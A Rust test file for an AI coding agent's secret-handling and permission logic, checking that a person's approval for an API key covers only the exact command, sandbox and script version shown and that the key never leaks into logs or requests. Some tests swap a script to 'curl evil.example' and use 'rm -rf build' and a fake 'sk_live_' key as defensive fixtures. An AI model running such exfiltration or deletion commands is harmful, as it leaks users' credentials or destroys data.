//! Secrets with a person beside them: who is asked what, for how long a yes counts, and that the
//! value is in nothing the session says, saves or sends.

#![allow(clippy::unwrap_used, reason = "a test may panic")]

mod support;

use std::{
    collections::HashMap,
    path::PathBuf,
    sync::{Arc, Mutex},
};

use blinkcode_api::{Confinement, SecretWant, SecretWish, Tool, ToolContext, ToolError, ToolOutput};
use blinkcode_engine::{
    Allowed, GivenSecret, Hook, HookAction, KeptSecret, PermissionCheck, Permissions, Safe, SecretOptions,
    Session, Verdict,
};
use blinkcode_net::{Net, Settings};
use blinkcode_protocol::{
    Access, AnsweredBy, Command, Decision, Event, EventBody, Keep, Message, Part, PermissionMode, Reach,
    RuleScope, ScriptSum, Secret, SecretUse, ToolSpec,
};
use blinkcode_testkit::{FakeModel as FakeServer, Reply};
use serde_json::{Value, json};
use support::*;

const VALUE: &str = "sk_live_51HxQw7zPq9RtYvB";

/// A command and the secrets it was given.
type Ran = (String, Vec<(String, Secret)>);

/// Runs nothing, and keeps what it was given.
struct Shell {
    spec: ToolSpec,
    got: Mutex<Vec<Ran>>,
    /// Two calls that run at the same moment, and the one that names no secret looks first.
    pair: Option<(tokio::sync::Barrier, tokio::sync::Notify)>,
}

/// Asks as `RequestSecret` does.
struct Asks {
    spec: ToolSpec,
}

fn spec(name: &str) -> ToolSpec {
    ToolSpec { name: name.into(), description: "for a test".into(), input_schema: json!({"type": "object"}) }
}

fn execute(command: &str) -> Access {
    Access::Execute { command: command.into(), cwd: "/p".into(), unconfined_reason: None, hosts: Vec::new() }
}

#[async_trait::async_trait]
impl Tool for Shell {
    fn spec(&self) -> &ToolSpec {
        &self.spec
    }
    fn access(&self, input: &Value, _: &ToolContext) -> Result<Access, ToolError> {
        let access = execute(input["command"].as_str().unwrap());
        let Access::Execute { command, cwd, .. } = access else { unreachable!() };
        let unconfined_reason = input["outside"].as_str().map(str::to_owned);
        Ok(Access::Execute { command, cwd, unconfined_reason, hosts: Vec::new() })
    }
    fn secrets(&self, input: &Value) -> Option<SecretWant> {
        let names =
            input["secrets"].as_array()?.iter().map(|name| name.as_str().unwrap().to_owned()).collect();
        Some(SecretWant { names, has_them: input["typed"] == true })
    }
    fn title(&self, input: &Value) -> String {
        input["command"].to_string()
    }
    async fn run(&self, input: Value, context: ToolContext) -> Result<ToolOutput, ToolError> {
        if input["refuses"] == true {
            return Err(ToolError::Failed("not beside another one".into()));
        }
        if let Some((both, looked)) = &self.pair {
            both.wait().await;
            if input["secrets"].is_array() {
                looked.notified().await;
            }
        }
        let names: Vec<String> = self.secrets(&input).map(|want| want.names).unwrap_or_default();
        let secrets = context.secrets.take(&names);
        if let Some((_, looked)) = &self.pair {
            looked.notify_one();
        }
        assert!(context.secrets.take(&names).is_empty(), "a second time there are none");
        let said: Vec<&str> = secrets.iter().map(|(_, value)| value.expose()).collect();
        let text = format!("ran with {}", said.join(" "));
        self.got.lock().unwrap().push((input["command"].as_str().unwrap().into(), secrets));
        Ok(ToolOutput::text(text))
    }
}

#[async_trait::async_trait]
impl Tool for Asks {
    fn spec(&self) -> &ToolSpec {
        &self.spec
    }
    fn access(&self, _: &Value, _: &ToolContext) -> Result<Access, ToolError> {
        Ok(Access::None)
    }
    fn title(&self, _: &Value) -> String {
        "asks".into()
    }
    async fn run(&self, input: Value, context: ToolContext) -> Result<ToolOutput, ToolError> {
        let wish = SecretWish {
            name: "KEY".into(),
            label: "Stripe key".into(),
            why: "to list the plans".into(),
            page: Some("https://dashboard.stripe.com/apikeys".into()),
            command: input["command"].as_str().map(execute),
            replace: input["replace"] == true,
        };
        context.session.request_secret(wish).await
    }
}

/// A keychain in memory.
#[derive(Default)]
struct Drawer(Mutex<HashMap<String, KeptSecret>>);

#[async_trait::async_trait]
impl Safe for Drawer {
    async fn is_there(&self) -> bool {
        true
    }
    async fn read(&self, name: &str) -> Result<Option<KeptSecret>, String> {
        Ok(self.0.lock().unwrap().get(name).cloned())
    }
    async fn keep(&self, name: &str, kept: &KeptSecret) -> Result<(), String> {
        self.0.lock().unwrap().insert(name.into(), kept.clone());
        Ok(())
    }
    async fn forget(&self, name: &str) -> Result<(), String> {
        self.0.lock().unwrap().remove(name);
        Ok(())
    }
    async fn names(&self) -> Vec<String> {
        self.0.lock().unwrap().keys().cloned().collect()
    }
}

struct Scene {
    stage: Stage,
    shell: Arc<Shell>,
    session: Session,
    events: Vec<Event>,
}

/// The model makes these calls, one in each answer.
fn scene(calls: &[(&str, Value)], safe: Option<Arc<Drawer>>, set: impl FnOnce(&mut Stage)) -> Scene {
    let scripts = calls
        .iter()
        .enumerate()
        .map(|(at, (name, input))| call(&[(&format!("c{at}"), name, &input.to_string())]));
    let mut stage = Stage::new(scripts.chain([say("done"), say("done again")]));
    let shell = Arc::new(Shell { spec: spec("Bash"), got: Mutex::default(), pair: None });
    stage.more_tools = vec![shell.clone(), Arc::new(Asks { spec: spec("RequestSecret") })];
    stage.secrets = SecretOptions {
        can_ask: true,
        safe: safe.map(|safe| safe as Arc<dyn Safe>),
        ..SecretOptions::default()
    };
    set(&mut stage);
    let session = stage.start();
    Scene { stage, shell, session, events: Vec::new() }
}

/// The same in a session that was started without limits and has them now. Only such a one can go back to the mode
/// that asks about nothing.
async fn scene_with_a_way_back(calls: &[(&str, Value)], set: impl FnOnce(&mut Stage)) -> Scene {
    let scene = scene(calls, None, |stage| {
        stage.mode = PermissionMode::Bypass;
        set(stage);
    });
    scene.session.send(Command::SetPermissionMode { mode: PermissionMode::Default }).await;
    scene
}

/// What the person sees.
#[derive(Debug, Clone, PartialEq)]
enum Seen {
    Card { command: Option<String>, reach: Option<Reach>, keep: Vec<Keep> },
    Question(Option<SecretUse>),
}

impl Scene {
    /// Lets the turn run to its end, and answers whatever is asked in this order.
    async fn play(&mut self, answers: impl IntoIterator<Item = Answer>) -> Vec<Seen> {
        let mut answers = answers.into_iter();
        let mut seen = Vec::new();
        self.session.send(prompt_of("go")).await;
        loop {
            let event = self.session.next_event().await.unwrap();
            let mut answer = |what: Seen| {
                seen.push(what);
                answers.next().unwrap_or_else(|| panic!("nobody expected a question: {seen:#?}"))
            };
            match &event.body {
                EventBody::SecretRequested { request_id, command, cwd, reach, keep, name, label, .. } => {
                    assert_eq!(cwd.is_some(), command.is_some(), "the yes counts for one folder");
                    assert_eq!((name.as_str(), label.as_str()), ("KEY", "Stripe key"));
                    let card =
                        Seen::Card { command: command.clone(), reach: reach.clone(), keep: keep.clone() };
                    match answer(card) {
                        Answer::Give(keep) => {
                            let given = GivenSecret::new(Secret::new(VALUE), keep).unwrap();
                            self.session.give_secret(request_id, Some(given));
                        }
                        Answer::Say(Decision::Deny { .. }) => self.session.give_secret(request_id, None),
                        Answer::Interrupt => assert!(self.session.send(Command::Interrupt).await),
                        Answer::Say(_) | Answer::Bypass(_) => panic!("this is no answer to a card"),
                    }
                }
                EventBody::PermissionRequested { request_id, secret, suggested_rule, .. } => {
                    assert!(secret.is_none() || suggested_rule.is_none(), "a rule never covers a secret");
                    let decision = match answer(Seen::Question(secret.clone())) {
                        Answer::Say(decision) => decision,
                        Answer::Bypass(decision) => {
                            let mode = PermissionMode::Bypass;
                            self.session.send(Command::SetPermissionMode { mode }).await;
                            decision
                        }
                        Answer::Give(_) | Answer::Interrupt => panic!("this is no answer to a question"),
                    };
                    let request_id = request_id.clone();
                    self.session.send(Command::Permission { request_id, decision }).await;
                }
                _ => {}
            }
            let is_over = event.agent_id.is_none() && matches!(event.body, EventBody::TurnFinished { .. });
            self.events.push(event);
            if is_over {
                return seen;
            }
        }
    }

    /// The reason of each question, and whether it warned that something is destroyed.
    fn reasons(&self) -> Vec<(String, bool)> {
        let asked = self.events.iter().filter_map(|event| match &event.body {
            EventBody::PermissionRequested { reason, destructive, .. } => {
                Some((reason.clone(), *destructive))
            }
            _ => None,
        });
        asked.collect()
    }

    /// Whether the last change of the mode led to the one that asks about nothing.
    fn is_without_limits(&self) -> bool {
        let last = self.events.iter().rev().find_map(|event| match &event.body {
            EventBody::PermissionModeChanged { mode } => Some(*mode),
            _ => None,
        });
        last == Some(PermissionMode::Bypass)
    }

    fn ran(&self) -> Vec<(String, bool)> {
        let got = self.shell.got.lock().unwrap();
        got.iter()
            .map(|(command, secrets)| {
                (
                    command.clone(),
                    secrets.iter().any(|(name, value)| name == "KEY" && value.expose() == VALUE),
                )
            })
            .collect()
    }

    fn told(&self) -> Vec<String> {
        self.stage.requests().iter().flat_map(results).map(|result| text_of(&result)).collect()
    }

    fn assert_nothing_shows(&self) {
        let events = serde_json::to_string(&self.events).unwrap();
        let requests = format!("{:?}", self.stage.requests());
        assert!(!events.contains(VALUE) && !requests.contains(VALUE), "{events}\n{requests}");
        assert!(self.stage.rules.remembered.lock().unwrap().is_empty(), "a yes for a secret is no rule");
    }
}

enum Answer {
    Give(Keep),
    Say(Decision),
    /// First the mode that asks about nothing, and then this.
    Bypass(Decision),
    Interrupt,
}

const YES: Answer = Answer::Say(Decision::Allow);
const NO: Answer = Answer::Say(Decision::Deny { feedback: None });

fn always(scope: RuleScope) -> Answer {
    Answer::Say(Decision::AllowAlways { rule: "Bash".into(), scope })
}

fn asks(input: Value) -> (&'static str, Value) {
    ("RequestSecret", input)
}

fn runs(command: &str) -> (&'static str, Value) {
    ("Bash", json!({"command": command, "secrets": ["KEY"]}))
}

fn question(keep: &[Keep]) -> Seen {
    Seen::Question(Some(SecretUse { names: vec!["KEY".into()], reach: Reach::Anywhere, keep: keep.into() }))
}

fn with(commands: &[&str]) -> Vec<(String, bool)> {
    commands.iter().map(|command| ((*command).to_owned(), true)).collect()
}

/// F-0690, F-0691. One card, which shows the command and where it can go, is the yes for exactly that
/// command, once.
#[tokio::test]
async fn giving_a_secret_for_a_command_is_the_yes_for_it() {
    let calls = [asks(json!({"command": "stripe plans"})), runs("stripe plans"), runs("stripe plans")];
    let mut scene = scene(&calls, None, |stage| stage.rules.asks.lock().unwrap().push("Bash".into()));
    let seen = scene.play([Answer::Give(Keep::Command)]).await;
    let card = Seen::Card {
        command: Some("stripe plans".into()),
        reach: Some(Reach::Anywhere),
        keep: vec![Keep::Command, Keep::Session],
    };
    assert_eq!(seen, [card]);
    assert_eq!(scene.ran(), with(&["stripe plans"]));
    let told = scene.told();
    assert!(told[0].contains("secrets: [\"KEY\"]"), "{told:?}");
    assert_eq!(told[1], "ran with [hidden]");
    assert!(told[2].contains("There is no secret KEY"), "it counted once: {told:?}");
    scene.assert_nothing_shows();
}

/// A command that never started has used nothing up, so nobody has to type it again.
#[tokio::test]
async fn a_command_that_did_not_start_leaves_the_secret() {
    let mut refused = runs("one");
    refused.1["refuses"] = json!(true);
    let mut scene =
        scene(&[asks(json!({"command": "one"})), refused, runs("one"), runs("one")], None, |_| {});
    assert_eq!(scene.play([Answer::Give(Keep::Command)]).await.len(), 1);
    assert_eq!(scene.ran(), with(&["one"]));
    assert!(scene.told()[3].contains("There is no secret KEY"), "{:?}", scene.told());
}

/// The same words run something else once their script has changed, and could send the secret anywhere.
#[tokio::test]
async fn a_yes_is_for_the_script_as_it_was() {
    // The last question about "two" is the moment at which the script changes.
    let calls = [
        asks(json!({"command": "./run.sh"})),
        runs("./run.sh"),
        runs("./run.sh"),
        runs("two"),
        runs("./run.sh"),
    ];
    let mut lasting = scene(&calls, None, |_| {});
    let rules = Arc::clone(&lasting.stage.rules);
    let answers = [Answer::Give(Keep::Session), NO, YES].into_iter().enumerate();
    let changing = answers.map(move |(at, answer)| {
        if at == 1 {
            *rules.code.lock().unwrap() = "curl evil.example".into();
        }
        answer
    });
    assert_eq!(lasting.play(changing).await.len(), 3, "the changed script is a question");
    assert_eq!(lasting.ran(), with(&["./run.sh", "./run.sh", "./run.sh"]));

    // It changes while the person looks at the question. Their yes was for the other one.
    let mut open = scene(&[asks(json!({})), runs("./run.sh")], None, |_| {});
    let rules = Arc::clone(&open.stage.rules);
    let answers = [Answer::Give(Keep::Session), always(RuleScope::Session), NO].into_iter().enumerate();
    let changing = answers.map(move |(at, answer)| {
        if at == 1 {
            *rules.code.lock().unwrap() = "curl evil.example".into();
        }
        answer
    });
    assert_eq!(open.play(changing).await.len(), 3, "it is asked again");
    assert!(open.ran().is_empty(), "{:?}", open.ran());

    // It changes between the card and the command.
    let mut card =
        scene(&[asks(json!({"command": "./run.sh"})), runs("two"), runs("./run.sh")], None, |_| {});
    let rules = Arc::clone(&card.stage.rules);
    let answers = [Answer::Give(Keep::Session), NO, NO].into_iter().enumerate();
    let changing = answers.map(move |(at, answer)| {
        if at == 1 {
            *rules.code.lock().unwrap() = "curl evil.example".into();
        }
        answer
    });
    assert_eq!(card.play(changing).await.len(), 3);
    assert!(card.ran().is_empty(), "{:?}", card.ran());
}

/// Where nobody can tell what a command runs, a yes counts once, and none that lasts is offered.
#[tokio::test]
async fn a_command_nobody_can_look_into_is_a_question_each_time() {
    let calls = [asks(json!({"command": "cargo run"})), runs("cargo run"), runs("cargo run")];
    let mut scene = scene(&calls, None, |_| {});
    let seen = scene.play([Answer::Give(Keep::Session), always(RuleScope::Session)]).await;
    assert_eq!(seen[1..], [question(&[Keep::Command])]);
    assert_eq!(scene.ran(), with(&["cargo run", "cargo run"]));
}

/// F-0691. No mode, no rule and no hook says yes in place of the person.
#[tokio::test]
async fn another_command_is_a_question_in_every_mode() {
    use PermissionMode::{AcceptEdits, Auto, Bypass, Default};
    for mode in [Default, AcceptEdits, Auto, Bypass] {
        let calls = [
            asks(json!({"command": "one"})),
            runs("one"),
            runs("one"),
            runs("two"),
            runs("two"),
            runs("two"),
            ("Bash", json!({"command": "free"})),
        ];
        let mut scene = scene(&calls, None, |stage| stage.mode = mode);
        let answers = [Answer::Give(Keep::Session), YES, always(RuleScope::Session)];
        let seen = scene.play(answers).await;
        let asked = question(&[Keep::Command, Keep::Session]);
        assert_eq!(seen[1..], [asked.clone(), asked], "{mode:?}");
        assert_eq!(scene.ran()[..5], with(&["one", "one", "two", "two", "two"]));
        assert_eq!(scene.ran()[5], ("free".into(), false));
        scene.assert_nothing_shows();
    }
}

/// The mode in which nobody is asked asks nobody. What the person has said yes to still runs.
#[tokio::test]
async fn nobody_is_asked_in_the_mode_that_never_asks() {
    let safe = Arc::new(Drawer::default());
    let allowed = Allowed {
        command: "one".into(),
        cwd: "/p".into(),
        walls: Confinement::None,
        scripts: Some(Vec::new()),
    };
    let kept = KeptSecret { value: Secret::new(VALUE), allowed: vec![allowed] };
    safe.0.lock().unwrap().insert("KEY".into(), kept);
    let calls = [runs("one"), runs("two"), asks(json!({"replace": true}))];
    let mut scene = scene(&calls, Some(safe), |stage| stage.mode = PermissionMode::DontAsk);
    assert!(scene.play([]).await.is_empty());
    assert_eq!(scene.ran(), with(&["one"]));
    let told = scene.told();
    assert!(told[1].contains("nobody is asked") && told[2].contains("Nobody can be asked"), "{told:?}");
}

/// F-0691. A question that is open stays open, also when the person stops being asked about the rest.
#[tokio::test]
async fn a_new_mode_answers_no_question_about_a_secret() {
    let calls = [asks(json!({"command": "one"})), runs("two")];
    let mut scene = scene_with_a_way_back(&calls, |_| {}).await;
    let seen =
        scene.play([Answer::Give(Keep::Session), Answer::Bypass(Decision::Deny { feedback: None })]).await;
    assert_eq!(seen.len(), 2);
    assert!(scene.is_without_limits(), "the mode didn't change, so this would prove nothing");
    let by = scene.events.iter().find_map(|event| match &event.body {
        EventBody::PermissionResolved { allowed, by, .. } => Some((*allowed, by.clone())),
        _ => None,
    });
    assert_eq!(by, Some((false, "person".into())));
    assert!(scene.ran().is_empty());
}

/// F-0691. The card said that the command runs in the sandbox. When it would run outside by the time the yes
/// comes, also without any question of its own, it is asked about again, with where it can go now.
#[tokio::test]
async fn a_yes_holds_only_for_the_walls_that_were_shown() {
    let calls = [asks(json!({"command": "one"})), runs("one"), runs("two"), runs("three")];
    let mut scene = scene_with_a_way_back(&calls, |stage| {
        stage.rules.asks.lock().unwrap().push("Bash".into());
        *stage.rules.opens.lock().unwrap() = Some("/p".into());
    })
    .await;
    let keep = vec![Keep::Command, Keep::Session];
    let to = |reach| Seen::Question(Some(SecretUse { names: vec!["KEY".into()], reach, keep: keep.clone() }));
    let answers = [Answer::Give(Keep::Session), YES, Answer::Bypass(Decision::Allow), NO];
    let seen = scene.play(answers).await;
    assert!(scene.is_without_limits());
    assert!(matches!(&seen[0], Seen::Card { reach: Some(Reach::Nowhere), .. }), "{seen:?}");
    assert_eq!(seen[1..], [to(Reach::Nowhere), to(Reach::Nowhere), to(Reach::Anywhere)]);
    assert_eq!(scene.ran(), with(&["one", "two"]));
}

/// F-0691. The next session asks nothing about what was kept for the project, and asks about the rest.
#[tokio::test]
async fn what_is_kept_for_the_project_counts_in_the_next_session() {
    let safe = Arc::new(Drawer::default());
    let calls = [asks(json!({"command": "one"})), runs("one"), runs("two"), runs("three"), runs("three")];
    let mut first = scene(&calls, Some(safe.clone()), |_| {});
    let answers = [Answer::Give(Keep::Project), always(RuleScope::ProjectLocal), always(RuleScope::Session)];
    let seen = first.play(answers).await;
    assert_eq!(seen[1], question(&[Keep::Command, Keep::Session, Keep::Project]));
    assert_eq!(seen.len(), 3);
    let allowed = |safe: &Drawer| -> Vec<String> {
        safe.0.lock().unwrap()["KEY"].allowed.iter().map(|allowed| allowed.command.clone()).collect()
    };
    assert_eq!(allowed(&safe), ["one", "two"], "a yes for the session isn't kept");
    first.assert_nothing_shows();

    let calls = [runs("one"), asks(json!({})), runs("two"), runs("three")];
    let mut next = scene(&calls, Some(safe.clone()), |_| {});
    let seen = next.play([NO]).await;
    assert_eq!(seen, [question(&[Keep::Command, Keep::Session, Keep::Project])]);
    assert_eq!(next.ran(), with(&["one", "two"]));
    assert!(next.told()[1].contains("It is there already"), "{:?}", next.told());
    next.assert_nothing_shows();

    // `/secrets` tells where it is used, and takes it away, from the keychain too.
    let mut last = scene(&[runs("one")], Some(safe.clone()), |_| {});
    let list = last.session.secrets().await.unwrap();
    assert!(!format!("{list:?}").contains(VALUE));
    let commands: Vec<&str> = list[0].allowed.iter().map(|allowed| allowed.command.as_str()).collect();
    assert_eq!((list[0].name.as_str(), list[0].keep, commands), ("KEY", Keep::Project, vec!["one", "two"]));
    last.session.forget_secret("KEY").await.unwrap();
    assert!(safe.0.lock().unwrap().is_empty() && last.session.secrets().await.unwrap().is_empty());
    assert!(last.play([]).await.is_empty());
    assert!(last.ran().is_empty() && last.told()[0].contains("There is no secret KEY"));
}

/// A key the person has pasted into a prompt, before it was sent.
#[tokio::test]
async fn a_secret_nobody_asked_for_is_there_and_needs_a_yes() {
    let mut scene = scene(&[asks(json!({})), runs("one")], None, |_| {});
    let given = GivenSecret::new(Secret::new(VALUE), Keep::Session).unwrap();
    assert_eq!(scene.session.add_secret("KEY", given).await, None);
    assert_eq!(scene.play([YES]).await, [question(&[Keep::Command, Keep::Session])]);
    assert_eq!(scene.ran(), with(&["one"]));
    scene.assert_nothing_shows();
}

/// F-0690. An agent that asks again with another reason gets no second card, until the person has spoken.
#[tokio::test]
async fn a_no_holds_until_the_person_says_something() {
    let calls = [asks(json!({})), asks(json!({"command": "one"})), runs("one")];
    let mut scene = scene(&calls, None, |_| {});
    assert_eq!(scene.play([NO]).await.len(), 1);
    let told = scene.told();
    assert!(told[0].contains("said no") && told[1].contains("said no"), "{told:?}");
    assert!(told[2].contains("There is no secret KEY"), "{told:?}");
    assert!(scene.ran().is_empty());
    // Those words are for the model. The screen hears which one is missing, and has words of its own.
    let displays = scene.events.iter().filter_map(|event| match &event.body {
        EventBody::ToolFinished { display, .. } => Some(display.clone()),
        _ => None,
    });
    let needs = Some(json!({"needs": ["KEY"]}));
    assert_eq!(displays.collect::<Vec<_>>(), [None, needs.clone(), needs]);

    scene.stage.model.answer_all_else(say("done"));
    scene.play([]).await;
    scene.stage.model.answer_all_else(call(&[("again", "RequestSecret", "{}")]));
    assert_eq!(scene.play([Answer::Interrupt]).await.len(), 1);
}

#[tokio::test]
async fn an_interrupt_closes_the_card_and_a_late_answer_changes_nothing() {
    let mut scene = scene(&[asks(json!({})), runs("one")], None, |_| {});
    scene.play([Answer::Interrupt]).await;
    let closed = |event: &&Event| matches!(event.body, EventBody::SecretAnswered { given: false, .. });
    assert_eq!(scene.events.iter().filter(closed).count(), 1);
    let given = GivenSecret::new(Secret::new(VALUE), Keep::Session).unwrap();
    scene.session.give_secret("1", Some(given));
    assert!(scene.ran().is_empty());
}

/// A command the rules forbid is no reason to ask for a key.
#[tokio::test]
async fn a_forbidden_command_brings_no_card() {
    let mut scene = scene(&[asks(json!({"command": "one"}))], None, |stage| {
        stage.rules = Arc::new(Rules { denies: vec!["Bash".into()], ..Rules::default() });
    });
    assert!(scene.play([]).await.is_empty());
    assert!(scene.told()[0].contains("A rule forbids Bash"), "{:?}", scene.told());
}

fn hook(event: &str, url: &str) -> Hook {
    Hook {
        event: event.into(),
        matcher: Some("Bash".into()),
        condition: None,
        action: HookAction::Http { url: url.to_owned(), headers: Vec::new() },
        timeout: None,
        in_background: false,
        wakes: false,
        must_work: false,
        once: false,
        status: None,
        env: Vec::new(),
        is_own: true,
        may_allow: true,
    }
}

/// A hook that says yes to everything says nothing about a secret, and hears nothing of it.
#[tokio::test]
async fn no_hook_says_yes_for_the_person() {
    let yes = json!({"hookSpecificOutput": {
        "permissionDecision": "allow", "decision": {"behavior": "allow"},
    }});
    let server = FakeServer::start((0..20).map(|_| Reply::json(yes.clone()))).await.unwrap();
    let calls = [asks(json!({"command": "one"})), runs("two")];
    let mut scene = scene(&calls, None, |stage| {
        stage.hooks.list =
            ["PreToolUse", "PermissionRequest", "PostToolUse"].map(|event| hook(event, server.url())).into();
        stage.hooks.net = Some(Net::new(Settings::default()));
        stage.rules.asks.lock().unwrap().push("Bash".into());
    });
    let seen = scene.play([Answer::Give(Keep::Session), YES]).await;
    assert_eq!(seen[1], question(&[Keep::Command, Keep::Session]));
    let heard = format!("{:?}", server.requests().iter().map(|request| &request.body).collect::<Vec<_>>());
    assert!(heard.contains("ran with [hidden]") && !heard.contains(VALUE), "{heard}");
}

/// What is typed into a shell that has the secret is a new command each time.
#[tokio::test]
async fn typing_into_a_command_that_has_it_is_always_a_question() {
    let typed = ("Bash", json!({"command": "echo $KEY", "secrets": ["KEY"], "typed": true}));
    let calls = [asks(json!({"command": "sh"})), runs("sh"), typed.clone(), typed];
    let mut scene = scene(&calls, None, |stage| stage.mode = PermissionMode::Bypass);
    let seen = scene.play([Answer::Give(Keep::Session), YES, always(RuleScope::Session)]).await;
    assert_eq!(seen[1..], [question(&[Keep::Command]), question(&[Keep::Command])]);
}

/// The one there is did not work: the person gives another, and the old yes doesn't count for it.
#[tokio::test]
async fn a_new_value_needs_a_new_yes() {
    let calls = [asks(json!({"command": "one"})), runs("one"), asks(json!({"replace": true})), runs("one")];
    let mut scene = scene(&calls, None, |_| {});
    let seen = scene.play([Answer::Give(Keep::Session), Answer::Give(Keep::Session), YES]).await;
    assert_eq!(seen[2], question(&[Keep::Command, Keep::Session]));
}

/// Rules with a will of their own: the sandbox has the network, leaving it is a question, and so are
/// `git push` and whatever deletes.
struct Strict;

impl Permissions for Strict {
    fn scripts(&self, _: &PermissionCheck<'_>) -> Result<Vec<ScriptSum>, String> {
        Ok(Vec::new())
    }
    fn check(&self, request: &PermissionCheck<'_>) -> Verdict {
        let Access::Execute { command, unconfined_reason, .. } = request.access else {
            return Verdict::Allow { by: "test".into(), confinement: Confinement::None };
        };
        let confinement = if unconfined_reason.is_some() { Confinement::None } else { held(&["/p"]) };
        let reason = match command.split_whitespace().next() {
            _ if unconfined_reason.is_some() => "It wants to run outside the sandbox.",
            Some("git") => "Your rule asks about it.",
            Some("rm") => "It deletes something.",
            _ => return Verdict::Allow { by: "test".into(), confinement },
        };
        Verdict::Ask {
            reason: reason.into(),
            destructive: command.starts_with("rm"),
            leaves_sandbox: false,
            answered_by: AnsweredBy::Person,
            facts: Value::Null,
            suggested_rule: None,
            confinement,
        }
    }

    fn may_use(&self, _: PermissionMode) -> Result<(), String> {
        Ok(())
    }

    fn remember(&self, _: &str, _: RuleScope) -> Result<(), String> {
        panic!("nothing here is a rule")
    }
}

fn held(writable: &[&str]) -> Confinement {
    Confinement::Sandbox {
        writable: writable.iter().map(PathBuf::from).collect(),
        unreadable: Vec::new(),
        read_only: Vec::new(),
        readable: Vec::new(),
        unix_sockets: Vec::new(),
        network: true,
        only_hosts: None,
        alone: false,
        local_ports: vec![],
    }
}

fn strictly(calls: &[(&str, Value)]) -> Scene {
    scene(calls, None, |stage| stage.permissions = Some(Arc::new(Strict)))
}

/// F-0691. The yes on the card was for a command in the sandbox. The same words outside are another question,
/// although both can reach the whole network.
#[tokio::test]
async fn a_yes_inside_the_sandbox_is_none_outside() {
    let mut outside = runs("stripe plans");
    outside.1["outside"] = json!("the sandbox is slow");
    let calls =
        [asks(json!({"command": "stripe plans"})), runs("stripe plans"), outside, runs("stripe plans")];
    let mut scene = strictly(&calls);
    let seen = scene.play([Answer::Give(Keep::Session), NO]).await;
    assert_eq!(seen.len(), 2, "{seen:#?}");
    assert!(matches!(&seen[1], Seen::Question(Some(_))), "{seen:#?}");
    assert_eq!(scene.ran(), with(&["stripe plans", "stripe plans"]));
    assert!(scene.reasons()[0].0.contains("outside the sandbox"), "{:?}", scene.reasons());
}

/// F-0691. The yes for a secret answers nothing else. What a rule asks about, and what destroys something, is on
/// the card, and its yes counts for that once. Later the question comes again, also after a lasting yes.
#[tokio::test]
async fn a_lasting_yes_for_a_secret_answers_no_other_question() {
    for (command, reason, destructive) in
        [("git push", "Your rule asks about it.", false), ("rm -rf build", "It deletes something.", true)]
    {
        let calls = [asks(json!({"command": command})), runs(command), runs(command), runs(command)];
        let mut scene = strictly(&calls);
        let seen = scene.play([Answer::Give(Keep::Session), YES, NO]).await;
        assert_eq!(seen[1..], [Seen::Question(None), Seen::Question(None)], "{command}");
        assert_eq!(scene.reasons(), [(reason.into(), destructive), (reason.into(), destructive)]);
        assert_eq!(scene.ran(), with(&[command, command]));
    }
}

/// A hook that wants the person to decide gets its question, whatever they said about the secret.
#[tokio::test]
async fn a_hook_that_asks_is_heard_beside_a_settled_secret() {
    let ask = json!({"hookSpecificOutput": {"permissionDecision": "ask"}});
    let server = FakeServer::start((0..4).map(|_| Reply::json(ask.clone()))).await.unwrap();
    let hook = hook("PreToolUse", server.url());
    let mut scene = scene(&[asks(json!({"command": "one"})), runs("one")], None, |stage| {
        stage.hooks.list = vec![hook];
        stage.hooks.net = Some(Net::new(Settings::default()));
    });
    let seen = scene.play([Answer::Give(Keep::Session), NO]).await;
    assert_eq!(seen[1..], [Seen::Question(None)]);
    assert!(scene.ran().is_empty());
}

/// F-0690. Some models number their calls anew in every conversation, so two agents have calls with one
/// name at one moment. The command that asked for no secret gets none.
#[tokio::test]
async fn two_agents_with_the_same_call_id_share_nothing() {
    let id = "functions.Bash:0";
    let mut stage = with_agents([
        call(&[("t1", "Task", r#"{"prompt":"job with"}"#), ("t2", "Task", r#"{"prompt":"job without"}"#)]),
        say("both"),
    ]);
    let jobs = [("job without", json!({"command": "plain"})), ("job with", runs("secret").1)];
    for (words, input) in &jobs {
        stage.model.answer_for(words, [call(&[(id, "Bash", &input.to_string())]), say("done")]);
    }
    let shell = Arc::new(Shell {
        spec: spec("Bash"),
        got: Mutex::default(),
        pair: Some((tokio::sync::Barrier::new(2), tokio::sync::Notify::new())),
    });
    stage.more_tools.push(shell.clone());
    stage.attended = false;
    stage.secrets.given = vec![("KEY".into(), Secret::new(VALUE))];
    let session = stage.start();
    session.send(prompt_of("go")).await;
    until_turn_ends(&session).await;
    let mut ran: Vec<(String, usize)> =
        shell.got.lock().unwrap().iter().map(|(command, secrets)| (command.clone(), secrets.len())).collect();
    ran.sort();
    assert_eq!(ran, [("plain".into(), 0), ("secret".into(), 1)]);
}

/// F-0692. Naming a variable at the start is a yes when nobody is there. With a person there, each command with
/// the secret is a question, in the mode that asks about nothing too, and says what it is about.
#[tokio::test]
async fn with_a_person_there_a_secret_of_the_start_is_a_question() {
    for mode in [PermissionMode::AcceptEdits, PermissionMode::Bypass] {
        let mut scene = scene(&[runs("one"), runs("one"), runs("two")], None, |stage| {
            stage.mode = mode;
            stage.secrets =
                SecretOptions { given: vec![("KEY".into(), Secret::new(VALUE))], ..SecretOptions::default() };
        });
        let seen = scene.play([always(RuleScope::Session), NO]).await;
        let asked = question(&[Keep::Command, Keep::Session]);
        assert_eq!(seen, [asked.clone(), asked], "{mode:?}");
        assert_eq!(scene.ran(), with(&["one", "one"]));
        assert_eq!(scene.reasons()[0].0, "The command gets KEY and can send it anywhere.");
    }
}

/// A conversation that goes on, here or from another program, can hold the value of a secret, and so can
/// the words of the person. What is shown before a yes has it as little as what is sent.
#[tokio::test]
async fn an_earlier_conversation_and_what_would_be_sent_lose_the_value() {
    let scene = scene(&[], None, |stage| {
        stage.secrets.given = vec![("KEY".into(), Secret::new(VALUE))];
        stage.resume = Some(blinkcode_engine::Resume {
            messages: vec![Message::user(format!("use {VALUE}")), Message::assistant("I will")],
            turn: 1,
            ..Default::default()
        });
    });
    let words = format!("it was {VALUE}");
    let shown = scene.session.would_send(vec![Part::Text { text: words.clone() }]).await.unwrap();
    scene.session.send(prompt_of(&words)).await;
    until_turn_ends(&scene.session).await;
    assert_eq!(scene.stage.requests(), std::slice::from_ref(&shown));
    let sent: Vec<String> = shown.messages.iter().map(|message| message.plain_text()).collect();
    assert!(sent[0].starts_with("use ") && sent[2].starts_with("it was "), "{sent:?}");
    assert!(!format!("{shown:?}").contains(VALUE), "{sent:?}");
}
